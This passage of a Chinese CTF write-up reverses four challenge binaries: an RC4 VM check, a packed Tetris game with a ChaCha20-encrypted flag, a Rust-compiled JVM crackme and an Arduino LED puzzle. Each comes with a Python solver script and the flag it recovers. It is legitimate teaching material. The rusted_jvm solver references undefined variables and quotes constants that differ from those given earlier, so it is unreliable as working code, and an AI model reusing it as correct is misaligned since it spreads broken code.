0x00CC:  08   SYS imm8 <Incomplete>
```

可以推断这一串指令实现了一个基于 RC4 加密算法的虚拟机校验程序：首先用硬编码的密钥 `xsw_key_2026` 初始化 RC4 的 S 盒，然后逐个读取输入字符与 RC4 密钥流进行异或加密，并将加密结果与代码中硬编码的 20 个目标密文（0x6E, 0x53, 0xEF... 等）进行比对，只有所有字符都匹配才会走向成功出口，否则触发跳转退出。

这里一开始push的一串就是密钥，然后后来会逐字节比对
```python
def rc4_keystream(key, n):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    
    i = j = 0
    out = []
    for _ in range(n):
        i = (i + 1) & 0xFF
        j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(S[(S[i] + S[j]) & 0xFF])
    return out

key = b"xsw_key_2026"

masks = bytes([
    0x6E, 0x53, 0xEF, 0xB6, 0xFE, 0xD1, 0xF4, 0xEC, 0x3C, 0x61, 
    0xC1, 0xD4, 0x74, 0x6D, 0x6C, 0x35, 0x8D, 0x04, 0x91, 0x1A,
    0x58, 0x41
])

ks = rc4_keystream(key, len(masks))

flag = bytes(m ^ k for m, k in zip(masks, ks))

print("RC4 Key  :", key.decode())
print("Flag:", flag.decode())

```

根据RC4密钥流生成算法，然后和汇编代码中的异或加密操作，就能还原出flag。
```
RC4 Key  : xsw_key_2026
Flag: XSWCTF{rc4_vmp_s0_fun}
```

---

# PerfectScore

## 先检查一下程序的逻辑

![](Snipaste_2026-11-15_15-21-22.png)

![](Snipaste_2026-11-15_15-23-55.png)

程序被加壳了，先用upx脱壳
![](Snipaste_2026-11-15_15-26-59.png)

![](Snipaste_2026-11-15_15-28-34.png)

尝试运行，是一个俄罗斯方块的游戏，考虑到这是一道逆向题，而一般加密逻辑都会在二进制文件里，先用strings看看这个文件里有哪些值得利用的信息，一般有用的信息都会比较长，所以执行 `strings -n 6 attatchment | less`，然后过滤掉乱码，并且只搜索长度大于6的字符串。

![](Snipaste_2026-11-15_15-47-03.png)
发现一些有用的东西，结合网上搜索的资料，这个Poly1305**通常与流密码ChaCha20结合使用形成认证加密方案**，并且被OpenSSL项目所采纳，现在输出了很多没用的信息，改变命令：`strings -n 6 attachment | grep -v '[][$]' | less`
还发现了 `Montgomery Multiplication for x86_64, CRYPTOGAMS by <https://github.com/dot-asm>`，这个用于OpenSSL，提供快速大数模幂运算，还有 `X25519 primitives for x86_64, CRYPTOGAMS by <https://github.com/dot-asm>`，也是OpenSSL库的一部分，那概率判断该文件中引用了openssl库

`strings -n 6 attatchment | grep -i "crypt\|evp\|ssl"`
![](Snipaste_2026-11-15_15-55-45.png)

一般正常的游戏不会含有openssl库和evp什么的，只有一种可能，该程序使用openssl库来进行加解密操作
在IDA的strings里搜索游戏中出现的字符串，然后xrefs交叉引用得到调用它们的位置

![](Snipaste_2026-11-15_15-57-05.png)
![](Snipaste_2026-11-15_15-57-44.png)

![](Snipaste_2026-11-15_16-08-09.png)

在这个函数有个switch语句，结合case3和4执行的语句来看，这里的0和1应该就是play normal和play hard。而且这两个分支最后都会执行sub_C3A30，进去看一下

![](Snipaste_2026-11-15_16-09-53.png)

![](Snipaste_2026-11-15_16-12-37.png)

顺藤摸瓜找一下调用这个字符串是在哪里，这样或许就能找到判断分数是否合适的逻辑了
![](Snipaste_2026-11-15_16-17-51.png)

这一段的逻辑比较反常，和之前的代码很不一样，首先是进行了许多位运算，然后还引用了很多常量。观察常量，都是一些数组存了很多十六进制
```c
  v74 = -120;
  for ( i = 1LL; i != 33; i += 2LL )
  {
    *((_BYTE *)&v108 + i + 7) = v74 ^ byte_6F1110[((_BYTE)i - 1) & 6] ^ byte_6F10A0[i - 1];
    *((_BYTE *)v109 + i) = (v74 + 29) ^ byte_6F1110[i & 7] ^ byte_6F10A0[i];
    v74 += 58;
  }
```

这里是在生成密钥，接着显式创建v96的初始化向量IV，负数是补码
![](Snipaste_2026-11-15_16-33-36.png)

可以发现密钥是256位的，IV是128位的，还是流密码，结合搜索，大概率就是ChaCha20

![](Snipaste_2026-11-15_16-35-40.png)

`  sub_14C5A0(v77, v78, 0LL, v109, v96);` 这个就是加密函数，因为刚刚处理好的v109和v96都被使用了

至此我们就得到了密钥，IV，和密文：byte_6F10D0，使用cryptography库就能完成解密了

```python
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms

data = open('attachment', 'rb').read()

tbl    = data[0x6F10A0 : 0x6F10A0 + 0x80]
target = data[0x6F10D0 : 0x6F10D0 + 0x40]
pad    = data[0x6F1110 : 0x6F1110 + 8]

# 还原IV
iv = bytes([b & 0xFF for b in [23, 30, 65, 75, -4, 92, 39, 19, 110, -55, 88, -50, 81, -86, 124, -60]])

# 还原KEY
key = bytearray(32)
v74 = -120
for i in range(1, 33, 2):
    key[i-1] = (v74 ^ pad[(i-1)&6] ^ tbl[i-1]) & 0xFF
    key[i]   = ((v74+29) ^ pad[i&7] ^ tbl[i]) & 0xFF
    v74 = (v74 + 58) & 0xFF

# 解密
flag = Cipher(algorithms.ChaCha20(bytes(key), iv), mode=None).decryptor().update(target).rstrip(b'\x00')

print(f"Flag: {flag.decode()}")
```

```
Flag: flag{NJwWCAIehR9Jihr3w3kMEi2obT27E1qwpWEg84}
```

---

# rusted_jvm

## 解压缩看内部内容

![](Snipaste_2026-11-15_16-53-31.png)

![](Snipaste_2026-11-15_16-55-41.png)

可以确认是rust编译到的jar

用luyten对rusted_jvm.class进行反编译，可以得到代码量及其庞大的伪代码
用 `java --module jdk.jdeps/com.sun.tools.javap.Main -p rusted_jvm.class` 能得到所有的函数名

![](Snipaste_2026-11-15_20-05-59.png)

重点关注到几个函数（因为其他函数大多都是函数名极其奇怪的）：

```java
public static byte[] block$b19f85af941276a1(org.rustlang.runtime.SliceView, org.rustlang.runtime.SliceView, org.rustlang.runtime.SliceView, long);

public static void store32(org.rustlang.runtime.SliceView, long, int);
public static byte[] derive(org.rustlang.runtime.SliceView, byte);

public static byte[] expand$f3de3afdd4d545bb$relative(org.rustlang.runtime.Pointer, long, long, org.rustlang.runtime.SliceView, byte);
public static byte[] expand$f3de3afdd4d545bb(org.rustlang.runtime.Pointer, org.rustlang.runtime.SliceView, byte);

public static void main(java.lang.String[]);
public static int rotl32(int, int);
public static boolean check$46e00ddbe547b82b(org.rustlang.runtime.SliceView);
```

找到了一个main函数，去luyten里看看，但是main函数没被反编译成功，不过可以通过字节码来得到这个main函数的逻辑：

调用了read_exact函数，并且强制要求读取准确的64字节。并且会调用check函数，返回值为boolean。如果check返回true，就打印correct，否则打印try again。具体字节码如下：
```java
58: bipush          64       // 准备分配 64 字节的数组
60: newarray        B        // 创建 byte[] 数组

199: aload_1        
200: aload           5
202: invokestatic    org/rustlang/std/io/stdio.read_exact$0fb42c64af8de715:(Lorg/rustlang/runtime/Pointer;Lorg/rustlang/runtime/SliceView;)Lorg/rustlang/core/result/Result_Unit_core_io_error_Error;  // 调用 read_exact函数

433: invokestatic    rusted_jvm/rusted_jvm.check$46e00ddbe547b82b:(Lorg/rustlang/runtime/SliceView;)Z  // 调用 check 函数
436: istore          7   // 保存返回值boolean，是否通过校验

443: iload           7     // 加载 check 的返回值
445: iconst_0               // 0 (即 false)
446: if_icmpeq       454    // 如果 check 返回 false，跳到 454 行

// --- 如果 check 返回 true (校验通过) ---
488: ldc_w           "correct\n"
504: invokestatic    org/rustlang/std/io/stdio._print:(...) // 打印 "correct\n"

// --- 如果 check 返回 false (校验失败) ---
454: ldc_w           "try again\n"
475: invokestatic    org/rustlang/std/io/stdio._print:(...) // 打印 "try again\n"

667: return                    // main 函数结束
```

## 现在去分析check函数的逻辑

```java
final byte[] derive = derive(new SliceView((Object)Pointer.retype(Pointer.constantCell(s, (Object)array, 64L, "org/rustlang/core/PointerCodec_Array64_of_u8_64bytes_137edaac3d", 1L), 1L, (String)null), 0, 64L), (byte)0);
        final String s2 = "rusted_jvm::memory::88d6db58ba9d2a04";
        final byte[] array2 = new byte[64];
        MemoryBytes.fillConstant(array2, 0, "\u00c2\u00c8>\u001b9`\u00c1\u00e792\u008f*\u008ec?\u00de\u0096\u00ee0\u0006\u001f\u00de\u00fa\u000ev\u001e!\u00ee\u00c9vV$\u00ecQ\u00cfiX]f\u00dcr!\u008e¯W\u00fa \u001e\u00e6kanO±\u0093\u00e4\u009e^]v\u008d\u00dai\u00dc");
        final byte[] derive2 = derive(new SliceView((Object)Pointer.retype(Pointer.constantCell(s2, (Object)array2, 64L, "org/rustlang/core/PointerCodec_Array64_of_u8_64bytes_137edaac3d", 1L), 1L, (String)null), 0, 64L), (byte)1);
```

可以发现这里调用了两次derive函数，接下来去分析derive函数，发现derive函数只是对expan的一个包装

![](Snipaste_2026-11-15_20-13-26.png)

这里就是往array和array2进行一些十六进制数据的填充，然后向Rust内存写入一些数据，比如byte数组，后面跟着一堆数字。最后再定义一个16次的循环。下面的循环会将derive1的前十六字节和刚刚那个byte数组进行一个异或并存储到这个cellAligned指向的byte数组
```java
((byte[])Pointer.arrayCarrier(cellAligned.getObject(), "[B"))[(int)value] = (byte)(((((byte[])Pointer.arrayCarrier(cellAligned.getObject(), "[B"))[(int)value] & 0xFF) ^ n) & 0xFF);
```

![](Snipaste_2026-11-15_20-19-46.png)

这里接下来又会进入32次循环，同时对array3进行一个初始化。然后将derive的第16到47字节和和array3这个密钥数组进行一个异或并存储到这个cellAligned3所指向的数组，也就是array3

```java
final long x = value2 + 16L;
final int n2 = derive[(int)x] & 0xFF;
((byte[])Pointer.arrayCarrier(cellAligned3.getObject(), "[B"))[(int)value2] = (byte)(((((byte[])Pointer.arrayCarrier(cellAligned3.getObject(), "[B"))[(int)value2] & 0xFF) ^ n2) & 0xFF);
```

![](Snipaste_2026-11-15_20-30-28.png)

这里会生成一个8字节的数组，将derive1的第48到55字节和这个数组异或并存储到cellAligned5所指向的数组

```java
final byte[] array4 = new byte[64];
MemoryBytes.fillConstant(array4, 0, "v´L\u00d8½Y\u00f4\u007f\u00f6\u00f1¬\u00e1\u00ea*?\u0005\u0095¨\u00d8k\u00db\u00ec¨¶.4B\u00ce\u007f\u00ffl¹\u001e\u008e206\u00ee\r\u00ed\u008b\u0004\u009fS\u0002%H\u007f\u00c3\u00d95.\u001d\u00d6\u00f3\u00c9¾i\u00f2\u00d2<\u00ca\u0086U");
final byte[] array5 = array4;
final int n4 = derive2[(int)value4] & 0xFF;
final int n5 = (n4 ^ (((byte[])Pointer.arrayCarrier(cellAligned3.getObject(), "[B"))[(int)remainderUnsigned] & 0xFF)) & 0xFF;
array5[(int)value4] = (byte)(((array5[(int)value4] & 0xFF) ^ n5) & 0xFF);
```

这个数组存储的是64字节的数据，这里似乎是使用derive2的数据和刚才的array3的数据进行异或存储到n5上后再把array5的值和n5异或后存储到array5上。
经对比，array2和array1的数据是一样的，所以这里就是把原先的  那个数据  和  cellAligned3  异或得到的数据再和  array5  的数据异或一次

```java
final byte[] array6 = (byte[])Pointer.arrayCarrier(cellAligned.getObject(), "[B");
final SliceView constant = new SliceView((Object)array6, 0, array6.length);
final byte[] array7 = (byte[])Pointer.arrayCarrier(cellAligned3.getObject(), "[B");
final SliceView key = new SliceView((Object)array7, 0, array7.length);
final byte[] array8 = (byte[])Pointer.arrayCarrier(cellAligned5.getObject(), "[B");

final byte[] block$b19f85af941276a1 = block$b19f85af941276a1(constant, key, new SliceView((Object)array8, 0, array8.length), 0L);
```

这里就调用了刚刚产生的几个数据组，其中array8就是cellAligned5，最后调用block函数，参数是array8，也就是cellAligned5数组，这里block函数就是用于生成64字节的ChaCha20密钥流的函数（通过分析block函数而得，确定加密算法是ChaCha20）

### block函数：

![](Snipaste_2026-11-15_20-59-33.png)

```java
cellAligned8.set((Object)Mono_641.into_iter$6411458063b5bb11(new Range_usize(0L, 64L)));
final int n7 = ((byte[])Pointer.arrayCarrier((Object)input, "[B"))[(int)value5] & 0xFF; // 这是输入
final int n8 = (n7 ^ (block$b19f85af941276a1[(int)value5] & 0xFF)) & 0xFF; // 用我们的输入来异或ChaCha20密钥流
n6 = ((n6 | ((n8 ^ (array5[(int)value5] & 0xFF)) & 0xFF)) & 0xFF); // 将输入生成的密文再异或flag
return n6==0;  // 这里就是当所有字节比对结果都为0，就返回true
```

最后这里循环64次，来校验自己的输入和目标flag是否相等

## 分析解密逻辑

所以现在我们已经知道了flag的密文是存储在array4上的，一开始是用derive2的第i个字节和32字节的array3的第i%32个字节进行异或后得到n5掩码，再将其和n5进行异或，得到中间变量，相当于：

```
array3[i]=array3[i]^derive[i+16], 0<=i<32     // 生成32字节的密钥
array5[i] = array4[i] ^ derive2[i] ^ array3[i%32]
```

```
(input ^ block) ^ array5 = 0
// 也就是将我们的输入和生成的密钥流异或生成的数据必须得等于array5
```

所以可以算出  `input = block ^ array5`，这样我们执行 block ^ array5后就能得到flag了

现在 derive, array3, array4, derive2, block我们都有了，就能写解密函数了

针对ChaCha20，我们有以下几个数据：

```
初始 Seed（用于生成 derive 和 derive2）：
C2C83E1B3960C1E7328F2A8E633FDE96EE30061FDEFA0E761E21EEC9765624EC51CF69585D66DC72218EAF57FAA01EE66B616E4FB193E49E5E5D768DDA69DC

Key 的初始常量：
95FC6B7B144865A2448E3C720537B50198D04FE7CF6250EF8E3A3BF0D2A7CE53

Nonce 的初始常量：
7B596F4F4C974AF9

目标密文（Array4）：
76B44CD8BD59F47FF6F1ACE1EA2A3F0595A8D86BDBECA8B62E3442CE7FFF6CB91E8E323036EE0DED8B049F530225487FC3D9352E1DD6F3C9BE69F2D23CCA8655
```

第一步就是先算出array5，然后对各个数据进行计算。此外derive函数会对array原先的数据进行变换，所以逆向expand函数后，

```rust
fn expand(seed: &[u8], domain: u8) -> [u8; 64] {
    let mut state = [0u32; 16];
    for i in 0..16 { state[i] = load32_le(seed, i*4); }

    let d = domain as u32;
    state[0]  ^= d.wrapping_mul(0x9E3779B9);
    state[5]  ^= d.wrapping_mul(0x85EBCA77);
    state[10] ^= d;

    for _ in 0..6 {
        for j in 0..4 {
            arx_round(&mut state, j, j+4, j+8, j+12);       // 列轮
        }
        for j in 0..4 {
            let t = j * 3;
            arx_round(&mut state, t%4, (t+5)%16, (t+10)%16, (t+15)%16); // 对角轮
        }
    }

    let mut out = [0u8; 64];
    for i in 0..16 { store32_le(&mut out, i*4, state[i]); }
    out
}
```

就可以得到derive的逻辑

于是我们完全模拟derive和各个步骤：

## exp

```python
#!/usr/bin/env python3
import struct

M32 = 0xFFFFFFFF
DIAG = ((0, 5, 10, 15), (3, 8, 13, 2), (2, 11, 0, 5), (1, 14, 3, 8))

def rotl32(x, n):
    x &= M32
    return ((x << n) | (x >> (32 - n))) & M32

def arx_round(s, a, b, c, d, r=(5, 13, 17, 9)):
    s[a] = (s[a] + s[b]) & M32; s[d] = rotl32(s[d] ^ s[a], r[0])
    s[c] = (s[c] + s[d]) & M32; s[b] = rotl32(s[b] ^ s[c], r[1])
    s[a] = (s[a] + s[b]) & M32; s[d] = rotl32(s[d] ^ s[a], r[2])
    s[c] = (s[c] + s[d]) & M32; s[b] = rotl32(s[b] ^ s[c], r[3])

def quarter_round(s, a, b, c, d):
    arx_round(s, a, b, c, d, (16, 12, 8, 7))

def block(A, B, C, counter):
    w = [struct.unpack("<I", A[i*4:i*4+4])[0] for i in range(4)]
    w += [struct.unpack("<I", B[i*4:i*4+4])[0] for i in range(8)]
    w += [counter & M32, (counter >> 32) & M32]
    w += [struct.unpack("<I", C[i*4:i*4+4])[0] for i in range(2)]
    x = list(w)
    for _ in range(10):
        quarter_round(x, 0, 4,  8, 12); quarter_round(x, 1, 5,  9, 13)
        quarter_round(x, 2, 6, 10, 14); quarter_round(x, 3, 7, 11, 15)
        quarter_round(x, 0, 5, 10, 15); quarter_round(x, 1, 6, 11, 12)
        quarter_round(x, 2, 7,  8, 13); quarter_round(x, 3, 4,  9, 14)
    return b"".join(struct.pack("<I", (x[i] + w[i]) & M32) for i in range(16))

def expand(key, nonce):
    s = [struct.unpack("<I", key[i*4:i*4+4])[0] for i in range(16)]
    n = nonce & 0xFF
    s[0]  ^= (n * 0x9E3779B9) & M32
    s[5]  ^= (n * 0x85EBCA6B) & M32
    s[10] ^= n
    for _ in range(6):
        for i in range(4):
            arx_round(s, i, i + 4, i + 8, i + 12)
        for t in DIAG:
            arx_round(s, *t)
    return b"".join(struct.pack("<I", v) for v in s)

KEY = bytes.fromhex(
    "c2c83e1b3960c1e739328f2a8e633fde96ee30061fdefa0e761e21eec9765624"
    "ec51cf69585d66dc72218eaf57faa01ee66b616e4fb193e49e5e5d768dda69dc")
CONST_A = bytes.fromhex("0e8e769c775cf8558fb8b2186b625cee")
CONST_B = bytes.fromhex("95fc6b7b144865a2448e3c720537b50198d04fe7cf6250ef8e3a3bf0d2a7ce53")
CONST_C = bytes.fromhex("7b596f4f4c974af7")
REG11 = []
for i in range(64):
    val = array4[i] ^ derive2[i] ^ realKey[i % 32]
    REG11.append(val)
REG11 = bytes.fromhex(
    "4eb001278b8c90160958bc367f81a5547b7ae36faf59e6ebcdbb55118837c141"
    "7eb56aace032d0346d32c29cd15f373847ec32425f71990cf11a7a105c33822a")

def ks_block():
    ks0 = expand(KEY, 0)
    A = bytes(CONST_A[i] ^ ks0[i]          for i in range(16))
    B = bytes(CONST_B[i] ^ ks0[16 + i]     for i in range(32))
    C = bytes(CONST_C[i] ^ ks0[48 + i]     for i in range(8))
    return block(A, B, C, 0)

def solve():
    KS = ks_block()
    return bytes(a ^ b for a, b in zip(REG11, KS))

if __name__ == "__main__":
    print(solve().decode())
```





---

# Iot

# LED Maze

AI：https://chat.deepseek.com/share/aj7ecii21ik8a15abj

## 先阅读ino程序代码

![Snipaste_2026-11-14_11-36-40.png](<../pictures/Snipaste_2026-11-14_11-36-40.png>)

程序这里建立了一个引脚映射表

![Snipaste_2026-11-14_11-38-29.png](<../pictures/Snipaste_2026-11-14_11-38-29.png>)

初始化程序这里设置引脚是用于输出的，此外，将其初始状态设置为低电平，就是全部熄灭

![Snipaste_2026-11-14_11-39-40.png](<../pictures/Snipaste_2026-11-14_11-39-40.png>)

这里是核心代码，会遍历密码本，然后从低位到高位一位位拆开密码值，同时如果该位为0就输出低电平，否则为高电平。最后又全部还原为低电平。这道题根据现有信息，只有密码本有蹊跷

尝试按照题目逻辑来进行一个点灯操作。这里需要注意的是，结合题目给的开发板图
![circuit.png](<../pictures/circuit.png>)

LED7在最高位，结合开发板A0到A5和2,3的位置可以确认各个灯的位置，然后按照每个引脚对应的灯的位置进行二进制重排，最后输出chr字符组合起来后就能得到flag了。

![](C:\Users\allkeyboard\AppData\Roaming\Typora\typora-user-images\image-20261114151921058.png)

```python
en=[0x29, 0x1d, 0x5d, 0x1c, 0x49, 0x4c, 0xbd, 
    0x39, 0x81, 0xd9, 0x7d, 0xc1, 0x8d, 0x95, 0x7d, 0xa8, 0xc1, 0x8d, 0xc8, 
0xdd, 0xc1, 0x8d, 0x95, 0x7d, 0xf8, 0xc1, 0xd1, 0xc9, 0xd8, 0x8d, 0xf9]

res=[]
ys={0:3,1:0,2:6,3:1,4:7,5:4,6:5,7:2}

for i in en:
    resM=list(range(8))
    for bit in range(8):
        bit_val = (i >> bit) & 0x01
        resM[ys[bit]]=bit_val
    res.append(resM)

for i in res:
    n=int(''.join(map(str, i)),2)
    print(chr(n),end='')

```



---



